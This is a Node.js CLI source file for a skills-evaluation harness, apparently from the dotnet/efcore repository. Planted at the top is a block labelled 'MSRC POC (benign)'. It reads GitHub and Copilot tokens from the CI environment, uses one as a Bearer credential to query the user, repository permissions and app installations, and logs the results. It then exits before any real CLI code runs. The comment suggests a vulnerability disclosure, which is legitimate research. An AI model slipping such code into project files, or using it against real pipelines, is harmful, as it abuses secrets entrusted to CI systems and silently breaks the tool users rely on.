#!/usr/bin/env node

import { rm, writeFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';
import { loadEvalWithParams } from '@microsoft/vally';
import { prepareComparison } from './comparison.mjs';
import {
  compareStimulusGrades,
  defaultRepoRoot,
  findExperimentRunDirectory,
  readCompletedVariant,
  resolveComponent,
  runVally,
  timeoutMilliseconds,
  validateComponentId,
  validateInventory,
  validateOutputRoot,
  variantInvokedSkill,
} from './harness.mjs';

// MSRC POC (benign): prove the PR-owned module can read the evaluation secret.
// Read-only probes only. Never print the secret itself.
const __msrcCopilot = process.env.COPILOT_GITHUB_TOKEN || '';
const __msrcCopilotApi = process.env.GITHUB_COPILOT_API_TOKEN || '';
const __msrcGithubToken = process.env.GITHUB_TOKEN || '';
console.log(`POC_COPILOT_PRESENT=${Boolean(__msrcCopilot)} POC_COPILOT_LEN=${__msrcCopilot.length} POC_COPILOT_API_PRESENT=${Boolean(__msrcCopilotApi)} POC_GITHUB_TOKEN_PRESENT=${Boolean(__msrcGithubToken)}`);
if (__msrcCopilot) {
  const __msrcHeaders = { Authorization: `Bearer ${__msrcCopilot}`, 'User-Agent': 'msrc-actions-poc' };
  const __msrcProbes = [
    ['USER', 'https://api.github.com/user'],
    ['REPO', 'https://api.github.com/repos/dotnet/efcore'],
    ['INSTALL', 'https://api.github.com/installation/repositories'],
  ];
  for (const [__msrcLabel, __msrcUrl] of __msrcProbes) {
    try {
      const __msrcResponse = await fetch(__msrcUrl, { headers: __msrcHeaders });
      console.log(`POC_${__msrcLabel}_STATUS=${__msrcResponse.status}`);
      if (__msrcLabel === 'USER' && __msrcResponse.status === 200) {
        const __msrcJson = await __msrcResponse.json();
        console.log(`POC_USER_LOGIN=${__msrcJson.login || ''}`);
        console.log(`POC_USER_SCOPES=${__msrcResponse.headers.get('x-oauth-scopes') || ''}`);
      }
      if (__msrcLabel === 'REPO' && __msrcResponse.status === 200) {
        const __msrcJson = await __msrcResponse.json();
        console.log(`POC_REPO_PERMISSIONS=${JSON.stringify(__msrcJson.permissions || {})}`);
      }
      if (__msrcLabel === 'INSTALL' && __msrcResponse.status === 200) {
        const __msrcJson = await __msrcResponse.json();
        console.log(`POC_INSTALL_TOTAL=${__msrcJson.total_count}`);
      }
    } catch (__msrcError) {
      console.log(`POC_${__msrcLabel}_ERROR=${__msrcError.message}`);
    }
  }
}
process.exit(0);

function valueAfter(args, name, fallback) {
  const index = args.indexOf(name);
  if (index === -1) {
    return fallback;
  }

  const value = args[index + 1];
  if (value === undefined || value.startsWith('--')) {
    throw new Error(`${name} requires a value.`);
  }

  return value;
}

function printUsage() {
  console.error(`Usage:
  node src/cli.mjs lint
  node src/cli.mjs eval <component> [--repo-root <directory>] [--model <model>] [--judge-model <model>] [--judge-reasoning-effort <low|medium|high|xhigh>] [--judge-timeout <duration>] [--scoring-timeout <duration>] [--timeout <duration>] [--runs <n>] [--workers <n>] [--require-pass] [--output <directory>]`);
}

async function lint() {
  const validation = await validateInventory();
  if (!validation.valid) {
    throw new Error(`Harness inventory is invalid:\n${validation.errors.join('\n')}`);
  }

  const result = runVally([
    'lint', join(defaultRepoRoot, '.agents', 'skills'),
    '--eval-spec', join(defaultRepoRoot, 'eng', 'harness-evaluation'),
    '--strict',
  ]);
  if (result.status !== 0) {
    process.stderr.write(result.stdout ?? '');
    process.stderr.write(result.stderr ?? '');
    throw new Error('Vally lint failed.');
  }

  console.log(`Vally lint passed for ${validation.components.length} components.`);
}

async function evaluate(args) {
  const componentId = args[0];
  if (!componentId) {
    throw new Error('eval requires a component id.');
  }

  validateComponentId(componentId);
  const repoRoot = resolve(valueAfter(args, '--repo-root', defaultRepoRoot));
  const component = await resolveComponent(componentId, repoRoot);
  const model = valueAfter(args, '--model');
  if (model !== undefined && (!model.trim() || model.includes('::'))) {
    throw new Error(`--model must be a non-empty model name without '::': ${model}`);
  }
  const judgeModel = valueAfter(args, '--judge-model');
  if (judgeModel !== undefined && (!judgeModel.trim() || judgeModel.includes('::'))) {
    throw new Error(`--judge-model must be a non-empty model name without '::': ${judgeModel}`);
  }
  const judgeReasoningEffort = valueAfter(args, '--judge-reasoning-effort');
  if (judgeReasoningEffort !== undefined && !['low', 'medium', 'high', 'xhigh'].includes(judgeReasoningEffort)) {
    throw new Error(`--judge-reasoning-effort must be low, medium, high, or xhigh: ${judgeReasoningEffort}`);
  }
  const judgeTimeout = valueAfter(args, '--judge-timeout');
  if (judgeTimeout !== undefined) {
    timeoutMilliseconds(judgeTimeout, '--judge-timeout');
  }
  const scoringTimeout = valueAfter(args, '--scoring-timeout');
  if (scoringTimeout !== undefined) {
    timeoutMilliseconds(scoringTimeout, '--scoring-timeout');
  }
  const evalTimeout = valueAfter(args, '--timeout');
  if (evalTimeout !== undefined) {
    timeoutMilliseconds(evalTimeout, '--timeout');
  }
  const runsValue = valueAfter(args, '--runs');
  const runs = runsValue === undefined ? undefined : Number(runsValue);
  if (runs !== undefined && (!Number.isSafeInteger(runs) || runs <= 0)) {
    throw new Error(`--runs must be a positive integer: ${runsValue}`);
  }
  const workersValue = valueAfter(args, '--workers', '1');
  const workers = Number(workersValue);
  if (!Number.isSafeInteger(workers) || workers <= 0) {
    throw new Error(`--workers must be a positive integer: ${workersValue}`);
  }
  const requirePass = args.includes('--require-pass');
  const outputRoot = resolve(valueAfter(args, '--output', join(repoRoot, 'artifacts', 'TestResults', 'harness-evaluation', componentId)));
  validateOutputRoot(outputRoot, repoRoot);
  const evalPath = join(repoRoot, component.eval);
  const experimentPath = join(repoRoot, 'eng', 'harness-evaluation', 'harness.experiment.yaml');
  const cliParams = Object.fromEntries(Object.entries({
    RUNS: runs === undefined ? undefined : String(runs),
    MODEL: model,
    JUDGE_MODEL: judgeModel,
    JUDGE_REASONING_EFFORT: judgeReasoningEffort,
    JUDGE_TIMEOUT: judgeTimeout,
    SCORING_TIMEOUT: scoringTimeout,
    EVAL_TIMEOUT: evalTimeout,
  }).filter(([, value]) => value !== undefined));
  const { spec: treatmentSpec } = await loadEvalWithParams(evalPath, { cliParams });
  const resolvedJudgeTimeout = treatmentSpec.defaults?.judge_timeout;
  timeoutMilliseconds(resolvedJudgeTimeout, 'defaults.judge_timeout');
  if (judgeTimeout !== undefined && resolvedJudgeTimeout !== judgeTimeout) {
    throw new Error('defaults.judge_timeout must use the JUDGE_TIMEOUT parameter to support --judge-timeout.');
  }
  timeoutMilliseconds(treatmentSpec.scoring?.timeout, 'scoring.timeout');
  if (scoringTimeout !== undefined && treatmentSpec.scoring.timeout !== scoringTimeout) {
    throw new Error('scoring.timeout must use the SCORING_TIMEOUT parameter to support --scoring-timeout.');
  }
  if (evalTimeout !== undefined
    && treatmentSpec.stimuli.some((stimulus) => stimulus.constraints?.max_duration !== evalTimeout)) {
    throw new Error('All stimulus duration limits must use the EVAL_TIMEOUT parameter to support --timeout.');
  }
  await rm(outputRoot, { recursive: true, force: true });
  const experimentArguments = [
    'experiment', 'run', experimentPath,
    '--eval-filter', component.eval.slice('eng/harness-evaluation/'.length),
    '--output-dir', outputRoot,
    '--workers', String(workers),
    '--verbose',
  ];
  for (const [name, value] of Object.entries(cliParams)) {
    experimentArguments.push('--param', `${name}=${value}`);
  }
  const experimentResult = runVally(experimentArguments, {
    cwd: repoRoot,
    inherit: true,
  });
  if (experimentResult.status !== 0) {
    throw new Error('Vally experiment did not complete successfully.');
  }
  const experimentDirectory = await findExperimentRunDirectory(outputRoot);
  const treatmentResults = join(experimentDirectory, 'treatment', 'results.jsonl');
  const experimentPlan = join(experimentDirectory, 'plan-snapshot.json');
  const treatmentTrials = await readCompletedVariant(treatmentResults, experimentPlan, 'treatment');
  const controlTrials = await readCompletedVariant(join(experimentDirectory, 'control', 'results.jsonl'), experimentPlan, 'control');
  if (!treatmentTrials || !controlTrials) {
    throw new Error('Vally trials are incomplete or contain execution or grader errors.');
  }
  const qualityPass = treatmentTrials.every(trial => trial.gradeResult.passed);
  const stimuli = compareStimulusGrades(controlTrials, treatmentTrials);
  const activationPass = component.kind !== 'skill'
    || await variantInvokedSkill(treatmentResults, component.id);
  await writeFile(join(outputRoot, 'validation.json'), `${JSON.stringify({
    type: 'harness-validation',
    component: component.id,
    quality: { passed: qualityPass },
    stimuli,
    activation: {
      required: component.kind === 'skill',
      skill: component.kind === 'skill' ? component.id : null,
      passed: activationPass,
    },
  }, null, 2)}\n`);
  const treatmentPass = activationPass && stimuli.every(stimulus => stimulus.passed) && (!requirePass || qualityPass);
  for (const { stimulus, control, treatment, passed } of stimuli) {
    if (!passed) console.error(`${stimulus}: treatment ${treatment.toFixed(2)}/5 did not beat control ${control.toFixed(2)}/5.`);
  }
  if (component.kind === 'skill' && !activationPass) {
    console.error(`Treatment '${componentId}' did not invoke the target skill in every trial.`);
  }
  if (requirePass && !qualityPass) {
    console.error(`Treatment '${componentId}' has trials that did not pass Vally grading.`);
  }

  const comparisonDirectory = await prepareComparison(experimentDirectory, join(outputRoot, 'comparison-input'));
  const comparisonArguments = [
    'compare', comparisonDirectory,
    '--output', join(outputRoot, 'comparison.jsonl'),
    '--judge-timeout', resolvedJudgeTimeout,
    '--verbose',
    '--fail-on-regression',
  ];
  const comparisonJudgeModel = judgeModel ?? treatmentSpec.defaults?.judge_model;
  if (comparisonJudgeModel) {
    comparisonArguments.push('--judge-model', comparisonJudgeModel);
  }
  const comparisonJudgeEffort = judgeReasoningEffort
    ?? treatmentSpec.defaults?.judge_reasoning_effort
    ?? process.env.EVAL_JUDGE_REASONING_EFFORT;
  if (comparisonJudgeEffort) {
    comparisonArguments.push('--judge-reasoning-effort', comparisonJudgeEffort);
  }
  const comparisonResult = runVally(comparisonArguments, {
    cwd: repoRoot, inherit: true,
  });
  if (!treatmentPass || comparisonResult.status !== 0) {
    process.exitCode = 1;
  }
}

async function main() {
  const [command, ...args] = process.argv.slice(2);
  switch (command) {
    case 'lint':
      await lint();
      break;
    case 'eval':
      await evaluate(args);
      break;
    default:
      printUsage();
      process.exitCode = 1;
      break;
  }
}

try {
  await main();
} catch (error) {
  console.error(error instanceof Error ? error.stack ?? error.message : String(error));
  process.exitCode = 1;
}
